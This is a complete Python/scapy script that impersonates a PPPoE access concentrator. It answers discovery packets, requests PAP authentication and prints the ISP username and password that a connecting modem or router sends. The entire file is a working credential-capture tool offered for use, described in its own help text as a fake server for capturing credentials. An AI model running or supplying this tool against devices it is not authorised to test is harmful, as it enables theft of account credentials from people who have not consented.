import sys
import argparse
import logging
from scapy.all import (
    Ether,
    PPPoE,
    PPPoED,
    PPPoED_Tags,
    PPPoETag,
    PPP,
    PPP_LCP_Configure,
    PPP_LCP_Auth_Protocol_Option,
    PPP_PAP_Request,
    get_if_hwaddr,
    sendp,
    sniff,
    conf
)

class PPPoEServer:
    def __init__(self, interface):
        self.interface = interface
        self.ac_name = b"MySuperRealServer"
        self.mac = self._get_mac_address()
        self._setup_logging()

    def _setup_logging(self):
        logging.basicConfig(
            format="%(asctime)s - %(levelname)s - %(message)s",
            level=logging.INFO
        )
        self.logger = logging.getLogger(__name__)

    def _get_mac_address(self):
        try:
            if self.interface:
                return get_if_hwaddr(self.interface)
            return get_if_hwaddr(conf.iface)
        except Exception:
            return "00:11:22:33:44:55"

    def _handle_padi(self, pkt):
        self.logger.info(f"PADI Captured from {pkt[Ether].src}")
        
        host_uniq = None
        if pkt.haslayer(PPPoED_Tags):
            for tag in pkt[PPPoED_Tags].tag_list:
                if tag.tag_type == 259:
                    host_uniq = tag.tag_value
                    break
        
        tags = [PPPoETag(tag_type=258, tag_value=self.ac_name)]
        if host_uniq:
            tags.append(PPPoETag(tag_type=259, tag_value=host_uniq))
        
        pado = Ether(src=self.mac, dst=pkt[Ether].src) / \
               PPPoED(code=7, sessionid=0) / \
               PPPoED_Tags(tag_list=tags)
        
        self.logger.info("Sending PADO response")
        sendp(pado, iface=self.interface, verbose=False)

    def _handle_padr(self, pkt):
        self.logger.info(f"PADR Captured from {pkt[Ether].src}. Starting session.")
        
        host_uniq = None
        if pkt.haslayer(PPPoED_Tags):
            for tag in pkt[PPPoED_Tags].tag_list:
                if tag.tag_type == 259:
                    host_uniq = tag.tag_value
                    break

        tags = [PPPoETag(tag_type=258, tag_value=self.ac_name)]
        if host_uniq:
            tags.append(PPPoETag(tag_type=259, tag_value=host_uniq))

        pads = Ether(src=self.mac, dst=pkt[Ether].src) / \
               PPPoED(code=101, sessionid=1) / \
               PPPoED_Tags(tag_list=tags)
        
        self.logger.info("Sending PADS. Session ID: 1")
        sendp(pads, iface=self.interface, verbose=False)

        lcp_req = Ether(src=self.mac, dst=pkt[Ether].src) / \
                  PPPoE(sessionid=1) / \
                  PPP(proto=0xc021) / \
                  PPP_LCP_Configure(code=1, id=1, options=[PPP_LCP_Auth_Protocol_Option(auth_protocol=0xc023)])
        
        self.logger.info("Sending LCP Config (PAP Auth requested)")
        sendp(lcp_req, iface=self.interface, verbose=False)

    def _handle_lcp_config(self, pkt):
        lcp_ack = Ether(src=self.mac, dst=pkt[Ether].src) / \
                  PPPoE(sessionid=1) / \
                  PPP(proto=0xc021) / \
                  PPP_LCP_Configure(code=2, id=pkt[PPP_LCP_Configure].id, options=pkt[PPP_LCP_Configure].options)
        sendp(lcp_ack, iface=self.interface, verbose=False)

    def _handle_pap_request(self, pkt):
        print("\n" + "#" * 50)
        print("  CREDENTIALS CAPTURED  ")
        print("#" * 50)
        try:
            user = pkt[PPP_PAP_Request].username.decode("utf-8", errors="ignore")
            password = pkt[PPP_PAP_Request].password.decode("utf-8", errors="ignore")
            print(f"\nUSERNAME : {user}")
            print(f"PASSWORD : {password}\n")
        except Exception:
            print("Raw data:")
            pkt.show()
        
        print("#" * 50 + "\n")
        sys.exit(0)

    def packet_handler(self, pkt):
        try:
            if pkt.haslayer(PPPoED):
                if pkt[PPPoED].code == 9:
                    self._handle_padi(pkt)
                elif pkt[PPPoED].code == 25:
                    self._handle_padr(pkt)
            
            elif pkt.haslayer(PPP_LCP_Configure):
                if pkt[PPP_LCP_Configure].code == 1:
                    self._handle_lcp_config(pkt)
            
            elif pkt.haslayer(PPP_PAP_Request):
                self._handle_pap_request(pkt)

        except Exception as e:
            self.logger.error(f"Error processing packet: {e}")

    def start(self):
        self.logger.info("--- Fake PPPoE Server ---")
        interface_name = self.interface if self.interface else f"Auto ({conf.iface})"
        self.logger.info(f"Target Interface: {interface_name}")
        self.logger.info(f"Server MAC: {self.mac}")
        self.logger.info("Waiting for modem connection...")
        
        sniff(iface=self.interface, prn=self.packet_handler)

def parse_args():
    parser = argparse.ArgumentParser(description="Fake PPPoE Server for capturing credentials.")
    parser.add_argument("-i", "--interface", help="Network interface to bind to (e.g., eth0)", default=None)
    return parser.parse_args()

if __name__ == "__main__":
    args = parse_args()
    server = PPPoEServer(interface=args.interface)
    server.start()

